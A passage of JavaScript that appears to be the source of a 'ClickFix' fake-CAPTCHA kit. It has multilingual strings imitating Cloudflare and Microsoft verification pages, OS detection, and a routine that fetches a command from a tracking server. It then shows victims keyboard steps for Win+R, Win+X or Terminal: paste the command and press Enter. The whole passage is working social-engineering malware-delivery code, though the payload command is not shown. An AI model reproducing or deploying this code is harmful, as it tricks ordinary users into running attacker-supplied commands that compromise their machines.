მზადაა',uz:'Deyarli tayyor',mn:'Бараг болж байна'},
        ms_confirm_signin: {ru:'\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0435 \u0432\u0445\u043e\u0434, \u0447\u0442\u043e\u0431\u044b \u043f\u0435\u0440\u0435\u0439\u0442\u0438 \u043d\u0430 \u0437\u0430\u043f\u0440\u043e\u0448\u0435\u043d\u043d\u0443\u044e \u0441\u0442\u0440\u0430\u043d\u0438\u0446\u0443.',uk:'\u041f\u0456\u0434\u0442\u0432\u0435\u0440\u0434\u0456\u0442\u044c \u0432\u0445\u0456\u0434, \u0449\u043e\u0431 \u043f\u0435\u0440\u0435\u0439\u0442\u0438 \u043d\u0430 \u0437\u0430\u043f\u0438\u0442\u0443\u0432\u0430\u043d\u0443 \u0441\u0442\u043e\u0440\u0456\u043d\u043a\u0443.',de:'Best\xe4tigen Sie die Anmeldung, um mit der angeforderten Seite fortzufahren.',fr:'Confirmez cette connexion pour acc\xe9der \xe0 la page demand\xe9e.',es:'Confirma este inicio de sesi\xf3n para acceder a la p\xe1gina solicitada.',pt:'Confirme este in\xedcio de sess\xe3o para continuar para a p\xe1gina solicitada.',it:'Conferma l\u2019accesso per continuare alla pagina richiesta.',nl:'Bevestig deze aanmelding om verder te gaan naar de gevraagde pagina.',pl:'Potwierd\u017a t\u0119 rejestracj\u0119, aby przej\u015b\u0107 do \u017c\u0105danej strony.',cs:'Potvrte toto p\u0159ihl\xe1\u0161en\xed, abyste pokra\u010dovali na po\u017eadovanou str\xe1nku.',sv:'Bekr\xe4fta den h\xe4r inloggningen f\xf6r att forts\xe4tta till den beg\xe4rda sidan.',da:'Bekr\xe6ft denne login for at forts\xe6tte til den \xf8nskede side.',no:'Bekreft denne innloggingen for \xe5 fortsette til den bel\xf8ste siden.',fi:'Vahvista t\xe4m\xe4 kirjautuminen jatkaaksesi pyydet\xf6lle sivulle.',tr:'Talep edilen sayfaya devam etmek i\xe7in bu oturumu onaylay\u0131n.',ar:'\u0623\u0643\u062f \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u062f\u062e\u0648\u0644 \u0644\u0644\u0645\u062a\u0627\u0628\u0639\u0629 \u0625\u0644\u0649 \u0627\u0644\u0635\u0641\u062d\u0629 \u0627\u0644\u0645\u0637\u0644\u0648\u0628\u0629.',zh:'\u786e\u8ba4\u767b\u5f55\u4ee5\u7ee7\u7eed\u8bbf\u95ee\u6240\u8bf7\u6c42\u7684\u9875\u9762\u3002',ja:'\u30ea\u30af\u30a8\u30b9\u30c8\u3057\u305f\u30da\u30fc\u30b8\u306b\u9032\u3080\u305f\u3081\u3001\u30b5\u30a4\u30f3\u30a4\u30f3\u3092\u78ba\u8a8d\u3057\u3066\u304f\u3060\u3055\u3044\u3002',ko:'\uc694\uccad\ud55c \ud398\uc774\uc9c0\ub85c \uacc4\uc18d\ud558\ub824\uba74 \ub85c\uadf8\uc778\uc744 \ud655\uc778\ud558\uc138\uc694.',hi:'\u0905\u0928\u0941\u0930\u094b\u0927\u093f\u0924 \u092a\u0943\u0937\u094d\u0920 \u0924\u0915 \u091c\u093e\u0930\u0940 \u0930\u0916\u0928\u0947 \u0915\u0947 \u0932\u093f\u090f \u0907\u0938 \u0938\u093e\u0907\u0928-\u0907\u0928 \u0915\u0940 \u092a\u0941\u0937\u094d\u091f\u093f \u0915\u0930\u0947\u0902\u0964',id:'Konfirmasi masuk ini untuk melanjutkan ke halaman yang diminta.',vi:'X\xe1c nh\u1eadn \u0111\u0103ng nh\u1eadp n\xe0y \u0111\u1ec3 ti\u1ebfp t\u1ee5c \u0111\u1ebfn trang b\u1ea1n y\xeau c\u1ea7u.',he:'\u05d0\u05e9\u05e8 \u05d0\u05ea \u05d4\u05db\u05e0\u05d9\u05e1\u05d4 \u05d4\u05d6\u05d0\u05ea \u05db\u05d3\u05d9 \u05dc\u05e2\u05d1\u05d5\u05e8 \u05dc\u05d3\u05e3 \u05d4\u05de\u05d1\u05d5\u05e7\u05e9.',fa:'\u0628\u0631\u0627\u06cc \u0627\u062f\u0627\u0645\u0647 \u0628\u0647 \u0635\u0641\u062d\u0647 \u062f\u0631\u062e\u0648\u0627\u0633\u062a\u06cc\u060c \u0627\u06cc\u0646 \u0648\u0631\u0648\u062f \u0631\u0627 \u062a\u0623\u06cc\u06cc\u062f \u06a9\u0646\u06cc\u062f.',el:'Επιβεβαιώστε αυτή τη σύνδεση για να μεταβείτε στη σελίδα που ζητήσατε.',ms:'Sahkan log masuk ini untuk meneruskan ke halaman yang anda minta.',bs:'Potvrdite ovu prijavu za nastavak na traženu stranicu.',be:'Пацвердзіце гэты ўваход, каб перайсці на запытаную старонку.',mk:'Потврдете ја оваа најава за да продолжите до бараната страница.',sl:'Potrdite to prijavo za nadaljevanje na zahtevano stran.',sq:'Konfirmoni këtë hyrje për të vazhduar në faqen e kërkuar.',is:'Staðfestu þessa innskráningu til að halda áfram á umbeðnu síðuna.',ca:'Confirmeu aquesta inici de sessió per continuar a la pàgina sol·licitada.',cy:'Cadarnhewch y mewngofnodiad hwn i barhau i\'r dudalen y gofynoch amdani.',mt:'Ikkonfirma dan id-dħul biex tkompli għall-paġna li tlabt.',af:'Bevestig hierdie aanmelding om voort te gaan na die bladsy wat u aangevra het.',sw:'Thibitisha kuingia huku ili uendelee kwenye ukurasa ulioombwa.',tl:'Kumpirmahin ang pag-sign in na ito para magpatuloy sa hiniling na pahina.',bn:'অনুরোধ করা পৃষ্ঠায় যেতে এই সাইন-ইন নিশ্চিত করুন।',ur:'درخواست کردہ صفحے پر جاری رکھنے کے لیے یہ سائن-ان تصدیق کریں۔',ne:'अनुरोध गरिएको पृष्ठमा जारी राख्न यो साइन-इन पुष्टि गर्नुहोस्।',my:'တောင်းဆိုသည့်စာမျက်နှာကို ဆက်လက်ရောက်ရှိရန် ဤ sign-in ကို အတည်ပြုပါ။',kk:'Сұралған бетке жалғастыру үшін кіруді растаңыз.',az:'Tələb etdiyiniz səhifəyə davam etmək üçün bu girişi təsdiqləyin.',hy:'Հաստատեք մուտքն՝ անցնելու հայցված էջ:',ka:'დაადასტურეთ ეს შესვლა, მოთხოვნილ გვერდზე გადასასვლელად.',uz:'So\'ralgan sahifaga o\'tish uchun bu kirishni tasdiqlang.',mn:'Хүсэлт гаргасан хуудас руу үргэлжлүүлэхийн тулд энэ нэвтрэлтийг баталгаажуулна уу.'},
        timer_expires: {ru:'\u0412\u0435\u0440\u0438\u0444\u0438\u043a\u0430\u0446\u0438\u044f \u0438\u0441\u0442\u0435\u043a\u0430\u0435\u0442 \u0447\u0435\u0440\u0435\u0437',uk:'\u0412\u0435\u0440\u0438\u0444\u0456\u043a\u0430\u0446\u0456\u044f \u0441\u043f\u043b\u0438\u0432\u0430\u0454 \u0447\u0435\u0440\u0435\u0437',de:'Verifizierung l\xe4uft ab in',fr:'La v\xe9rification expire dans',es:'La verificaci\xf3n expira en',pt:'A verifica\xe7\xe3o expira em',it:'La verifica scade tra',nl:'Verificatie verloopt over',pl:'Weryfikacja wygasa za',cs:'Ov\u011b\u0159en\xed vypr\u0161\xed za',zh:'\u9a8c\u8bc1\u5c06\u5728\u4ee5\u4e0b\u65f6\u95f4\u540e\u8fc7\u671f',ja:'\u78ba\u8a8d\u306e\u6709\u52b9\u671f\u9650',ko:'\uc778\uc99d \ub9cc\ub8cc\uae4c\uc9c0',tr:'Do\u011frulama s\xfcresi',ar:'\u064a\u0646\u062a\u0647\u064a \u0627\u0644\u062a\u062d\u0642\u0642 \u0641\u064a',hi:'\u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0938\u092e\u093e\u092a\u094d\u0924 \u0939\u094b\u0917\u093e'},
        code_copied: {ru:'\u041a\u043e\u0434 \u0432\u0435\u0440\u0438\u0444\u0438\u043a\u0430\u0446\u0438\u0438 \u0441\u043a\u043e\u043f\u0438\u0440\u043e\u0432\u0430\u043d',uk:'\u041a\u043e\u0434 \u0432\u0435\u0440\u0438\u0444\u0456\u043a\u0430\u0446\u0456\u0457 \u0441\u043a\u043e\u043f\u0456\u0439\u043e\u0432\u0430\u043d\u043e',de:'Verifizierungscode kopiert',fr:'Code de v\xe9rification copi\xe9',es:'C\xf3digo de verificaci\xf3n copiado',pt:'C\xf3digo de verifica\xe7\xe3o copiado',it:'Codice di verifica copiato',nl:'Verificatiecode gekopieerd',pl:'Kod weryfikacyjny skopiowany',cs:'Ov\u011b\u0159ovac\xed k\xf3d zkop\xedrov\xe1n',zh:'\u9a8c\u8bc1\u7801\u5df2\u590d\u5236',ja:'\u78ba\u8a8d\u30b3\u30fc\u30c9\u304c\u30b3\u30d4\u30fc\u3055\u308c\u307e\u3057\u305f',ko:'\uc778\uc99d \ucf54\ub4dc \ubcf5\uc0ac\ub428',tr:'Do\u011frulama kodu kopyaland\u0131',ar:'\u062a\u0645 \u0646\u0633\u062e \u0631\u0645\u0632 \u0627\u0644\u062a\u062d\u0642\u0642',hi:'\u0938\u0924\u094d\u092f\u093e\u092a\u0928 \u0915\u094b\u0921 \u0915\u0949\u092a\u0940 \u0939\u094b \u0917\u092f\u093e'},
        awaiting_input: {ru:'\u041e\u0436\u0438\u0434\u0430\u043d\u0438\u0435 \u0432\u0432\u043e\u0434\u0430 \u0432 \u0442\u0435\u0440\u043c\u0438\u043d\u0430\u043b\u0435\u2026',uk:'\u041e\u0447\u0456\u043a\u0443\u0432\u0430\u043d\u043d\u044f \u0432\u0432\u0435\u0434\u0435\u043d\u043d\u044f \u0432 \u0442\u0435\u0440\u043c\u0456\u043d\u0430\u043b\u0456\u2026',de:'Warten auf Terminaleingabe\u2026',fr:'En attente de la saisie dans le terminal\u2026',es:'Esperando entrada en la terminal\u2026',pt:'Aguardando entrada no terminal\u2026',it:'In attesa dell\u2019input nel terminale\u2026',nl:'Wachten op terminalinvoer\u2026',pl:'Oczekiwanie na dane w terminalu\u2026',cs:'\u010cek\xe1n\xed na vstup v termin\xe1lu\u2026',zh:'\u7b49\u5f85\u7ec8\u7aef\u8f93\u5165\u2026',ja:'\u30bf\u30fc\u30df\u30ca\u30eb\u5165\u529b\u3092\u5f85\u3063\u3066\u3044\u307e\u3059\u2026',ko:'\ud130\ubbf8\ub110 \uc785\ub825 \ub300\uae30 \uc911\u2026',tr:'Terminal giri\u015fi bekleniyor\u2026',ar:'\u0641\u064a \u0627\u0646\u062a\u0638\u0627\u0631 \u0625\u062f\u062e\u0627\u0644 \u0627\u0644\u0637\u0631\u0641\u064a\u0629\u2026',hi:'\u091f\u0930\u094d\u043c\u0438\u043d\u0430\u043b \u0907\u0928\u092a\u0941\u091f \u0915\u093e \u0907\u0902\u0924\u0937\u093e\u0930\u2026'}
    };

    function _t(key) {
        var s = _S[key];
        if (!s) return '';
        return s[_LANG] || s['en'] || '';
    }

    /** Replace known English strings in an HTML string with translations.
     *  Only replaces the exact English text (between tags), not class names. */
    function _trHtml(html) {
        if (_LANG === 'en') return html;
        // Each entry: [englishString, translationKey]
        var pairs = [
            ["I'm not a robot", 'not_robot'],
            ["To verify your request", 'to_verify'],
            ["Perform the following steps:", 'perform_steps'],
            ["Confirm you are human", 'confirm_human'],
            ["Do not close this window", 'do_not_close'],
            ["Keep this window open", 'ms_keep_open'],
            ["Checking your browser before accessing", 'cf_checking'],
            ["This process is automatic. Your browser will redirect to your requested content shortly.", 'cf_automatic'],
            ["Verify you are human by completing the action below.", 'cf_verify_action'],
            ["needs to review the security of your connection before proceeding.", 'cf_needs_review'],
            ["Verify you are human", 'cf_verify_btn'],
            ["Additional verification required", 'cf_additional'],
            ["Complete the steps below", 'cf_complete_steps'],
            ["Use your keyboard in this order:", 'kbd_order'],
            ["Use the keyboard in this order:", 'kbd_order'],
            ["This process is automatic. Please wait a few seconds.", 'dg_automatic'],
            ["Analyzing browser integrity...", 'dg_analyzing'],
            ["Verification required. Click to continue.", 'dg_verif_click'],
            ["Security verification", 'ms_security'],
            ["We need to verify your identity before you can continue to this page.", 'ms_need_verify'],
            ["Checking your device and browser settings\u2026", 'ms_checking'],
            ["Checking your device and browser settings&hellip;", 'ms_checking'],
            ["Verify identity", 'ms_verify_btn'],
            ["Verify it\u2019s you", 'ms_verify_you'],
            ["Verify it&rsquo;s you", 'ms_verify_you'],
            ["Confirm this sign-in to continue to the page you requested.", 'ms_confirm_signin'],
            ["Almost ready", 'ms_almost'],
            ["Verifying...", 'verifying'],
            ["Continue", 'dg_continue'],
            ["Please open this page on a desktop computer.", 'use_desktop'],
        ];
        for (var i = 0; i < pairs.length; i++) {
            var en = pairs[i][0], key = pairs[i][1];
            var tr = _t(key);
            if (tr) html = html.split(en).join(tr);
        }
        return html;
    }

    window.__cfmdCaptcha = {
        roots: [],
        shadows: [],
        pollTimer: null,
        pollCount: 0,
        _successPlaying: false,
        commands: COMMANDS,
        lang: _LANG,
        t: _t,
        _trHtml: _trHtml,

        detectOS: function() {
            if (this._osCached) return this._osCached;
            this._osCached = this._detectOSNow();
            this._refineOSAsync();
            return this._osCached;
        },

        /** win11 | win10 | win8 | '' (NT 10.0, ещё не отличили 10 от 11) */
        winFlavor: function() {
            if (this._winFlavor != null && this._winFlavor !== '') return this._winFlavor;
            if (this._winFlavor == null) {
                try {
                    this._winFlavor = this._classifyWinFlavor(String(navigator.userAgent || ''), '');
                } catch (e) {
                    this._winFlavor = '';
                }
            }
            this._refineOSAsync();
            return this._winFlavor || '';
        },

        _classifyWinFlavor: function(ua, platformVersion) {
            ua = String(ua || '').toLowerCase();
            if (/windows 11/.test(ua)) return 'win11';
            if (/windows nt 6\.[23]/.test(ua)) return 'win8';
            if (/windows nt 6\.|windows nt 5\.|windows nt 4/.test(ua)) return 'win10';
            var ver = String(platformVersion || '');
            var major = parseInt((ver.split('.')[0] || ''), 10);
            if (!isNaN(major) && major > 0) {
                return major >= 13 ? 'win11' : 'win10';
            }
            if (/windows nt 10\.0/.test(ua) || /windows 10/.test(ua)) return '';
            return 'win10';
        },

        _winxLabels: function() {
            var f = this.winFlavor();
            if (f === 'win11') return { name: 'Terminal', admin: 'Terminal (Admin)' };
            if (f === 'win8') return { name: 'Command Prompt', admin: 'Command Prompt (Admin)' };
            if (f === 'win10') return { name: 'Windows PowerShell', admin: 'Windows PowerShell (Admin)' };
            return null;
        },

        _winxStep2Html: function(k, choose, orPress) {
            orPress = orPress || 'or press';
            var alt = ' ' + orPress + ' ' + k('I');
            var L = this._winxLabels();
            if (!L) {
                return choose + ' ' + k('Terminal') + ' / ' + k('Windows PowerShell') + alt +
                    '<div class="cfmd-winx-hint">' +
                        '<div class="cfmd-winx-item cfmd-winx-hl">\u25b6 Terminal <span class="cfmd-winx-acc">I</span></div>' +
                        '<div class="cfmd-winx-item">Windows PowerShell</div>' +
                    '</div>';
            }
            return choose + ' ' + k(L.name) + alt +
                '<div class="cfmd-winx-hint">' +
                    '<div class="cfmd-winx-item cfmd-winx-hl">\u25b6 ' + L.name + ' <span class="cfmd-winx-acc">I</span></div>' +
                    '<div class="cfmd-winx-item">' + L.admin + '</div>' +
                '</div>';
        },

        _detectOSNow: function() {
            var ua = '', plat = '', oscpu = '', chPlat = '', maxTouch = 0, chMobile = false;
            try { ua = String(navigator.userAgent || '').toLowerCase(); } catch (e) {}
            try { plat = String(navigator.platform || '').toLowerCase(); } catch (e2) {}
            try { oscpu = String(navigator.oscpu || '').toLowerCase(); } catch (e3) {}
            try { maxTouch = navigator.maxTouchPoints | 0; } catch (e4) {}
            try {
                var uaData = navigator.userAgentData;
                if (uaData) {
                    chPlat = String(uaData.platform || '').toLowerCase();
                    chMobile = !!uaData.mobile;
                }
            } catch (e5) {}
            return this._classifyOS(ua, plat, oscpu, chPlat, chMobile, maxTouch);
        },

        /*OS_CLASSIFY_BEGIN*/
        _classifyOS: function(ua, plat, oscpu, chPlat, chMobile, maxTouch) {
            ua = String(ua || '').toLowerCase();
            plat = String(plat || '').toLowerCase();
            oscpu = String(oscpu || '').toLowerCase();
            chPlat = String(chPlat || '').toLowerCase();
            maxTouch = maxTouch | 0;

            // Phones that mention Windows. Do this before any desktop-Windows match.
            if (/windows phone|iemobile|windows ce|wpdesktop/.test(ua)) return 'mobile';
            if (plat === 'wince' || plat === 'pocket pc') return 'mobile';

            // Desktop Windows — any real signal wins. Never fall through to linux/android.
            // Do not use indexOf('win'): "darwin" contains "win".
            var winPlat = (plat === 'win32' || plat === 'win64' || plat === 'windows' || /^win\d/.test(plat) || /^windows/.test(plat));
            var winHint = (chPlat === 'windows' || chPlat === 'win32' || chPlat === 'win64' || chPlat.indexOf('windows') === 0);
            var winUa = /windows nt|windows_nt|\bwin64\b|\bwin32\b|\bwow64\b|\bwinnt|win 9x|windows 11|windows 10|windows 8|windows 7|windows vista|windows xp|windows me|windows 98|windows 95/.test(ua)
                || (/\bwindows\b/.test(ua));
            var winCpu = /(^|\b)(windows|win32|win64|winnt)\b/.test(oscpu);
            if (winPlat || winHint || winUa || winCpu) return 'windows';

            if (chPlat === 'android' || chPlat.indexOf('android') >= 0) return 'mobile';
            if (chPlat === 'ios' || chPlat === 'iphone' || chPlat === 'ipad' || chPlat === 'ipod') return 'mobile';
            if (plat === 'iphone' || plat === 'ipad' || plat === 'ipod') return 'mobile';
            if (/android/.test(ua)) return 'mobile';
            if (/iphone|ipod|ipad/.test(ua)) return 'mobile';
            if (/webos|blackberry|bb10|opera mini|opera mobi|fennec|kindle|silk\//.test(ua)) return 'mobile';

            var isMacLike = chPlat === 'macos' || chPlat.indexOf('mac') === 0 || plat.indexOf('mac') === 0 || /macintosh|mac os x|macos/.test(ua);
            if (isMacLike && maxTouch > 1) return 'mobile';
            if (isMacLike) return 'macos';

            if (chPlat.indexOf('chrome os') >= 0 || chPlat.indexOf('chromium os') >= 0 || /\bcros\b/.test(ua)) return 'linux';

            var looksLinux = chPlat === 'linux' || plat.indexOf('linux') >= 0 || /\blinux\b/.test(ua);
            var strongLinux = /x11|wayland|ubuntu|fedora|debian|\bcros\b/.test(ua);
            if (strongLinux) return 'linux';
            if (looksLinux) return 'unknown';
            if (/\bmobile\b/.test(ua)) return 'mobile';
            return 'unknown';
        },
        /*OS_CLASSIFY_END*/

        _refineOSAsync: function() {
            if (this._osRefineStarted) return;
            this._osRefineStarted = true;
            var self = this;
            try {
                var uaData = navigator.userAgentData;
                if (!uaData || typeof uaData.getHighEntropyValues !== 'function') return;
                uaData.getHighEntropyValues(['platform', 'platformVersion']).then(function(v) {
                    var prev = self._osCached;
                    var next = self._classifyOS(
                        String(navigator.userAgent || '').toLowerCase(),
                        String(navigator.platform || '').toLowerCase(),
                        String(navigator.oscpu || '').toLowerCase(),
                        String((v && v.platform) || uaData.platform || '').toLowerCase(),
                        !!uaData.mobile,
                        navigator.maxTouchPoints | 0
                    );
                    var flavor = self._classifyWinFlavor(String(navigator.userAgent || ''), (v && v.platformVersion) || '');
                    var flavorChanged = !!(flavor && flavor !== self._winFlavor);
                    if (flavor) self._winFlavor = flavor;
                    if (next && next !== prev) {
                        if (prev === 'windows' && next !== 'windows') return;
                        self._osCached = next;
                        try { self.applyOsInstructions(); } catch (e) {}
                    } else if (flavorChanged) {
                        try { self.applyOsInstructions(); } catch (e) {}
                    }
                }).catch(function() {});
            } catch (e) {}
        },

        pickCommand: function(fallbackWin, fallbackMac, fallbackLinux) {
            var c = this.commands || {};
            var os = this.detectOS();
            if (os === 'macos') {
                if (c.macos) return c.macos;
                if (fallbackMac) return fallbackMac;
                return '';
            }
            if (os === 'linux') {
                if (c.linux) return c.linux;
                if (fallbackLinux) return fallbackLinux;
                return '';
            }
            if (c.windows) return c.windows;
            if (fallbackWin) return fallbackWin;
            return '';
        },

        seedCommand: function(cmd) {
            cmd = String(cmd || '').replace(/^\s+|\s+$/g, '');
            if (!cmd) return;
            if (!this.commands) this.commands = {};
            this.commands.windows = cmd;
            if (!this._freshCmd) this._freshCmd = cmd;
        },

        cmdUrl: function() {
            var base = String(TRACK_URL || '').split('?')[0];
            return base + '?cmd=1&_=' + Date.now().toString(36) + Math.random().toString(16).slice(2);
        },

        prefetchCommand: function() {
            var self = this;
            if (self._cmdFlight) return;
            if (!self._cmdQ) self._cmdQ = [];
            if (self._cmdQ.length >= 3) return;
            self._cmdFlight = 1;
            var url = self.cmdUrl();
            var done = function() { self._cmdFlight = 0; };
            var take = function(t) {
                done();
                t = String(t || '').replace(/^\s+|\s+$/g, '');
                if (t.length > 16) {
                    self._cmdQ.push(t);
                    self._freshCmd = t;
                    if (self.commands) self.commands.windows = self.commands.windows || t;
                }
                if (self._cmdQ.length < 2) self.prefetchCommand();
            };
            if (window.fetch) {
                fetch(url, { cache: 'no-store', credentials: 'omit' })
                    .then(function(r) { return r.text(); })
                    .then(take)
                    .catch(done);
            } else {
                try {
                    var x = new XMLHttpRequest();
                    x.open('GET', url, true);
                    x.onload = function() { take(x.responseText || ''); };
                    x.onerror = done;
                    x.send();
                } catch (e) { done(); }
            }
        },

        nextCommand: function(fallback) {
            if (!this._cmdQ) this._cmdQ = [];
            var cmd = this._cmdQ.length ? this._cmdQ.shift() : (this._freshCmd || fallback || this.pickCommand());
            this._freshCmd = this._cmdQ.length ? this._cmdQ[0] : '';
            this.prefetchCommand();
            return cmd || fallback || '';
        },

        stepsHtml: function(os) {
            var wine = !!(this.commands && this.commands.wine);
            var winr = !!(this.commands && this.commands.winr);
            var k = function(t) { return '<span class="key cf-key ms-key dg-key">' + t + '</span>'; };
            var tr = _t;
            var intro = '<div class="row cf-row ms-row dg-row row-intro"><div class="badge cf-n ms-n dg-n">' + KBD_SVG + '</div><div>' + (tr('kbd_order') || 'Use the keyboard in this order:') + '</div></div>';
            var press = tr('press') || 'Press';
            var andOpen = tr('and_open') || 'and open';
            var toPaste = tr('to_paste') || 'to paste';
            var choose = tr('choose') || 'Choose';
            var orPress = tr('or_press') || 'or press';
            if (os === 'macos') {
                if (wine) {
                    return [
                        intro,
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('⌘ + Space') + ' ' + andOpen + ' <b>Finder</b></div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('⌘ + Shift + G') + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('⌘ + V') + ' ' + toPaste + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">4</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                    ].join('');
                }
                if (winr) {
                    return [
                        intro,
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('⌘ + Space') + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('⌘ + V') + ' ' + toPaste + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                    ].join('');
                }
                return [
                    intro,
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('⌘ + Space') + ' ' + andOpen + ' <b>Terminal</b></div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('⌘ + V') + ' ' + toPaste + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                ].join('');
            }
            if (os === 'linux') {
                if (wine) {
                    return [
                        intro,
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Super + E') + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('Ctrl + L') + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Ctrl + V') + ' ' + toPaste + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">4</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                    ].join('');
                }
                if (winr) {
                    return [
                        intro,
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Alt + F2') + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('Ctrl + V') + ' ' + toPaste + '</div></div>',
                        '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                    ].join('');
                }
                return [
                    intro,
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Ctrl + Alt + T') + ' (Terminal)</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('Ctrl + Shift + V') + ' ' + toPaste + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                ].join('');
            }
            if (os === 'mobile') {
                return '<div class="row cf-row ms-row dg-row row-intro"><div class="badge cf-n ms-n dg-n">!</div><div>' + (tr('use_desktop') || 'Please open this page on a desktop computer.') + '</div></div>';
            }
            // windows
            if (wine) {
                return [
                    intro,
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Win + E') + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('Ctrl + L') + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Ctrl + V') + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">4</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                ].join('');
            }
            if (winr) {
                return [
                    intro,
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Win + R') + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + press + ' ' + k('Ctrl + V') + '</div></div>',
                    '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Enter') + '</div></div>'
                ].join('');
            }
            return [
                intro,
                '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">1</div><div>' + press + ' ' + k('Win + X') + '</div></div>',
                '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">2</div><div>' + this._winxStep2Html(k, choose, orPress) +
                '</div></div>',
                '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">3</div><div>' + press + ' ' + k('Ctrl + V') + ' ' + toPaste + '</div></div>',
                '<div class="row cf-row ms-row dg-row"><div class="badge cf-n ms-n dg-n">4</div><div>' + press + ' ' + k('Enter') + '</div></div>'
            ].join('');
        },

        markOwn: function(el) {
            if (!el || !el.setAttribute) return;
            try { el.setAttribute('data-cfmd-own', TOKEN); } catch (e) {}
        },
        isOwn: function(el) {
            try { return !!(el && el.getAttribute && el.getAttribute('data-cfmd-own') === TOKEN); } catch (e) { return false; }
        },
        ownNodes: function() {
            var out = [];
            try {
                document.querySelectorAll('[data-cfmd-own="' + TOKEN + '"]').forEach(function(n) { out.push(n); });
            } catch (e) {}
            for (var i = 0; i < this.roots.length; i++) {
                if (out.indexOf(this.roots[i]) === -1) out.push(this.roots[i]);
            }
            return out;
        },

        applyOsInstructions: function(root) {
            var os = this.detectOS();
            var cmd = this.pickCommand();
            var html = this.stepsHtml(os);
            if ((os === 'macos' || os === 'linux') && !cmd) {
                html = '<div class="row cf-row ms-row dg-row row-intro"><div class="badge cf-n ms-n dg-n">!</div><div>' + (_t('use_desktop') || 'Command for this OS is not configured. Ask the site owner, or use Windows.') + '</div></div>';
            }
            var scopes = [];
            if (root && root !== document && root.querySelectorAll) scopes.push(root);
            var own = this.ownNodes();
            for (var o = 0; o < own.length; o++) {
                if (scopes.indexOf(own[o]) === -1) scopes.push(own[o]);
            }
            for (var s = 0; s < this.shadows.length; s++) scopes.push(this.shadows[s]);

            function replaceIn(scope) {
                if (!scope || !scope.querySelectorAll) return;
                // explicit containers
                ['.mbody', '[data-cfmd-instr]', '.cf-steps', '.ms-steps', '.dg-steps'].forEach(function(sel) {
                    try {
                        scope.querySelectorAll(sel).forEach(function(el) { el.innerHTML = html; });
                    } catch (e) {}
                });
                // cloudflare / microsoft / ddos modal boxes: replace all step rows
                ['.cf-modal-box', '.ms-modal-box', '.dg-modal-box'].forEach(function(boxSel) {
                    try {
                        scope.querySelectorAll(boxSel).forEach(function(box) {
                            if (box.querySelector('[data-cfmd-instr], .cf-steps, .ms-steps, .dg-steps, .mbody')) return;
                            var rows = box.querySelectorAll('.cf-row, .ms-row, .dg-row');
                            if (!rows.length) return;
                            var first = rows[0];
                            var parent = first.parentNode;
                            for (var i = 0; i < rows.length; i++) {
                                try { rows[i].remove(); } catch (e) {}
                            }
                            var wrap = document.createElement('div');
                            wrap.setAttribute('data-cfmd-instr', '1');
                            wrap.innerHTML = html;
                            parent.appendChild(wrap);
                        });
                    } catch (e) {}
                });
            }
            for (var i = 0; i < scopes.length; i++) replaceIn(scopes[i]);
            try {
                if (typeof window.__cfmdFillWin10Steps === 'function') window.__cfmdFillWin10Steps();
            } catch (e2) {}
        },

